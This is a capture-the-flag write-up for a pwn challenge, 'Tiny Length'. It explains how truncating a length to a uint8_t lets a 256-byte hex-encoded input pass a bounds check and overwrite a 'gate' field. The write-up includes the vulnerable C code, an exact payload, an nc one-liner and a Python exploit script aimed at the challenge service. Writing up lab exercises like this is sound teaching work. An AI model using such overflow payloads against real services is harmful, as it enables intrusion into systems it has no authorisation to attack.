# Tiny Length — Solution

**Category:** Pwn | **Points:** 250 | **Type:** DynamicContainer (isolated TCP service, `fixture.c` provided)

## Flag

Not recorded in our notes. The flag is per-team and dynamic, so run the exploit below against your live instance to get it. The README gives the format as `PCC{64 uppercase hex}`. Our other solved fixtures returned flags with a `TAS{…}` prefix.

---

## Vulnerability / Concept

**Integer truncation (`size_t` → `uint8_t`) in a length check → overflow into an adjacent field.**

The importer stores the message length in **one byte** (`uint8_t small = (uint8_t)n`) and checks `small > 8` to make sure the data fits the 8-byte `field`. The real copy uses the **full** length `n`. If you send **256 bytes**, `small = 256 mod 256 = 0`, so the check passes, but `memcpy` copies all 256 bytes. Bytes 8–11 land in `gate`, which must equal `0xfeed1234`.

### Vulnerable code (from `fixture.c`, reformatted)

```c
/* request line = ASCII hex, 2 chars per byte -> data[], n = byte count (max 2048) */
for (i = 0; line[i] && line[i+1] && n < sizeof(data); i += 2) { ... data[n++] = x; }

struct {
    unsigned char field[8];       // +0
    uint32_t      gate;           // +8   <- target 0xfeed1234
    unsigned char padding[512];   // +12  (absorbs the rest, sizeof(s) = 524)
} s;
uint8_t small = (uint8_t)n;       // BUG: 256 -> 0
memset(&s, 0, sizeof(s));
if (small > 8) return 0;          // 0 > 8 ? no -> passes
if (n > sizeof(s)) return 0;      // 256 > 524 ? no -> passes
memcpy(s.field, data, n);         // 256 bytes: field, gate, padding
if (s.gate == 0xfeed1234) win();  // win() -> puts(flag)
```

---

## Step-by-step Procedure

1. **Read the protocol.** The request line is **hex text**, two hex chars per byte, ending with a newline. The decoded byte count is `n`.
2. **List the constraints on `n`:**
   - `(n mod 256) <= 8` (the truncated check)
   - `n <= 524` (`sizeof(s)`)
   - `n >= 12` (to reach and fill `gate` at offset 8..11)

   The values that satisfy all three are `256..264` and `512..520`. The simplest is **`n = 256`**.
3. **Lay out the 256 bytes:**
   - bytes 0–7: anything (filler for `field`), e.g. `00` × 8
   - bytes 8–11: `0xfeed1234` little-endian = `34 12 ed fe`
   - bytes 12–255: anything (it goes into `padding`), e.g. `00` × 244
4. **Hex-encode** them into 512 hex characters and send one line ending in `\n`. Zero bytes are fine because the input is hex text (`"00"`), not raw NULs.
5. **Read the reply** after the banner `Send one request line`. It is the flag.

---

## Key Insight

> The bounds check uses an 8-bit copy of the length, and the copy uses the real length. `256` is "0" to the check but 256 to `memcpy`. The large `padding[512]` means the second check (`n > sizeof(s)`) does not stop it either.

---

## Payload / Commands

### Exact payload (512 hex chars = 256 bytes)

```
00000000000000003412edfe00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000
```

Structure: `"00"*8` + `"3412edfe"` + `"00"*244`.

### Shell one-liner

```bash
python3 -c "import struct;print((b'\0'*8+struct.pack('<I',0xfeed1234)+b'\0'*244).hex())" | nc HOST PORT
```

### Python exploit (same as `exploit.py`)

```python
#!/usr/bin/env python3
import socket, struct, sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337

payload  = b"\x00" * 8                      # field[8]
payload += struct.pack("<I", 0xfeed1234)    # gate  -> 34 12 ed fe
payload += b"\x00" * 244                    # padding, total = 256 -> (uint8)256 = 0
assert len(payload) == 256

s = socket.create_connection((HOST, PORT))
print("[*] Banner:", s.recv(1024).decode().strip())
s.sendall(payload.hex().encode() + b"\n")
print("[+] Flag:", s.recv(4096).decode().strip())
s.close()
```

Run: `python3 exploit.py HOST PORT`

---

## Verification

1. **Local test** (Linux/WSL):
   ```bash
   gcc -w -o tl fixture.c
   { echo 'PCC{TEST}'; python3 -c "import struct;print((b'\0'*8+struct.pack('<I',0xfeed1234)+b'\0'*244).hex())"; } | ./tl
   # -> Send one request line
   # -> PCC{TEST}
   ```
   We ran this locally and it printed the test flag.
2. **Sanity checks:** with only 12 bytes (`00`×8 + `3412edfe`) the program exits silently, because `small = 12 > 8`. With 256 bytes but the wrong byte order (`feed1234`), it also prints nothing.
3. **Live:** the reply after the banner is `<PREFIX>{` + 64 uppercase hex + `}`. Submit it on the platform.
